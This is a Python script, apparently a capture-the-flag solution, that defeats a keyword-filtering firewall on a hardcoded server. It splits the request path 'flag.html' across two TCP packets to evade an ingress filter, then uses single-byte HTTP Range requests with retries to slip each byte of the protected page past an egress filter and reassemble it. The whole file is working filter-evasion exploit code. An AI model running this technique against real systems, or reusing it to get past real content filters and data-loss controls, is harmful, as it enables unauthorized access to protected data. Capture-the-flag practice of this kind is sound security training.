import socket
import time

TARGET_IP = "35.227.38.232"
TARGET_PORT = 5000

def get_byte_perfect(offset):
    # Retry loop for each specific byte
    attempts = 0
    while attempts < 5:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((TARGET_IP, TARGET_PORT))
            
            # 1. Ingress Bypass (Split the word 'flag' in the request)
            s.send(b"GET /fl")
            time.sleep(0.05) # Small delay to ensure two separate packets
            
            # 2. Egress Bypass (Request only 1 byte to hide 'flag' from the exit filter)
            request = (f"ag.html HTTP/1.1\r\n"
                       f"Host: {TARGET_IP}\r\n"
                       f"Range: bytes={offset}-{offset}\r\n"
                       f"Connection: close\r\n\r\n")
            s.send(request.encode())
            
            # Receive response
            response = b""
            while True:
                data = s.recv(4096)
                if not data: break
                response += data
            s.close()

            # Parse body (the part after \r\n\r\n)
            if b"\r\n\r\n" in response:
                char = response.split(b"\r\n\r\n")[1]
                if len(char) > 0:
                    return char.decode(errors='ignore')
            
            # If we got headers but no body, it might be a firewall reset
            attempts += 1
            time.sleep(0.1) 
        except Exception:
            attempts += 1
            time.sleep(0.2)
            
    return "?" # Indicates a hard failure after 5 retries

# Content-length was 213, let's grab a bit more just in case
full_flag_page = []
print("[*] Starting high-precision reassembly...")

for i in range(215):
    char = get_byte_perfect(i)
    full_flag_page.append(char)
    # Print progress to screen
    print(f"\rByte {i:03}: {''.join(full_flag_page)}", end="")
    # A small global delay to prevent server-side rate limiting
    time.sleep(0.02)

print("\n\n--- FINAL VERIFIED OUTPUT ---")
print("".join(full_flag_page))
